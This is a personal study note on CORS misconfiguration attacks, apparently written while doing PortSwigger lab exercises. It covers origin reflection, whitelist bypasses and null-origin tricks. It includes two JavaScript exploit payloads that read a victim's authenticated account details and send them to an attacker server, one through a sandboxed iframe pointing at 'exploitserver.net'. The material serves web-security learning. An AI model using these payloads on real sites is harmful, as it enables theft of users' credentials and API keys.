![[attack-on-cors.svg]]

**Cross-origin resource sharing** is a browser mechanism which enables access to resources outside of a given domain, which is good for extending and adding flexibilty, to the **same-origin policy (SOP)**. 

However, it can be used for cross-domain attacks as well, if a website is poorly configured and implemented. CORS is   **not**    a protection against cross-origin attacks, unlike CSRF. 

# Same-Origin Policy

It basically limits the ability for a website to interact with resources outside of the source domain. It generally allows a domain to issue request to other domains, but not to access responses!
However, many websites relies on third party domains, so it can be exploitable widely. 

To spot these kind of validitation, you should observe that the site will probably reflect the followings to the `Origin:` header's value:

`Access-Control-Allow-Origin:`
coming with
`Access-Control-Allow-Credentials: true`

# Vulnerabilities from CORS

CORS vulnerabilities are arises when it contain mistakes or overly convenient to ensure everything works (such as giving everything a `chmod +x` perm, lol)

## Practicional
(lab: CORS vuln with basic origin reflection)

As we observe how the server processes the user authentication, we can see an api called `/accountDetails`. As we intercept it, and send it to the repeater, we can see a suspicious header, called `Access-Control-Allow-Credentials: true`. We suspect from it that this site is vulnerable to **CORS** attacks. 

If we try to add an `Origin` header with a random value, we can check it:
![[Pasted image 20241010164732.png]]


![[Pasted image 20241107011536.png]]
From now on, we can create a HTML code, and add a javascript function, which will be sent to the admin, and gives back the additional information. The script would be something like:

```javascript
<script> 
	var req = new XMLHttpRequest(); 
	req.onload = reqListener;
	req.open('get','0a8b005a048286f88441590300870019.web-security-academy.net/accountDetails',true); 
	req.withCredentials = true; 
	req.send(); 
	
	function reqListener() { 
		location='/m4t3y?key='+this.responseText; 
	}; 
</script>
```

# Whitelists to Prevent CORS

Some whitelist implementations are incomplete, which can lead us to bypass these. 

Let's say the `Origin` header only allows sources from the website, beginning with `normal-website.com`. In this case, the attacker could simply register a domain `normal-website.com.evil-user.net`. And BOOM! Whitelist bypassed. 
Or the same works with suffixes, when the `normal-user.com` could be `hackersnormal-website.com`

_However, you should be **really** want to hack a website if you want to make this work. But if someone really wants to do it, the site is in danger!_



Another type of rule is the **null** value, which can be used in the following situations e.g:
- Cross-origin redirects.
- Requests from serialized data.
- Request using the `file:` protocol.
- Sandboxed cross-origin requests.

In this case, we could use a **sandboxed iframe cross-origin request**. Sounds cool right? Here is an example:

```JavaScript

<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
    var req = new XMLHttpRequest();
    req.onload = reqListener;
    req.open('get','https://vulnerable-site.com/credentials',true);
    req.withCredentials = true;
    req.send();
    function reqListener() {
        location='https://exploitserver.net/m4t3y?key='+encodeURIComponent(this.responseText);
    };
</script>"></iframe>

```


## Whitelist Bypass With Trusted Null Origin

We know from the source code that the site gets its API key from the `/accountDetails`. Let's make a request to that endpoint, and inject the header `Origin: null`

We can observe from the response that it's maybe vulnerable for CORS:
![[Pasted image 20241107033853.png]]

Now let's use the code above, and get those credentials! You should see something like:

![[Pasted image 20241107034553.png]]

You want to contiune this lab here:
https://portswigger.net/web-security/cors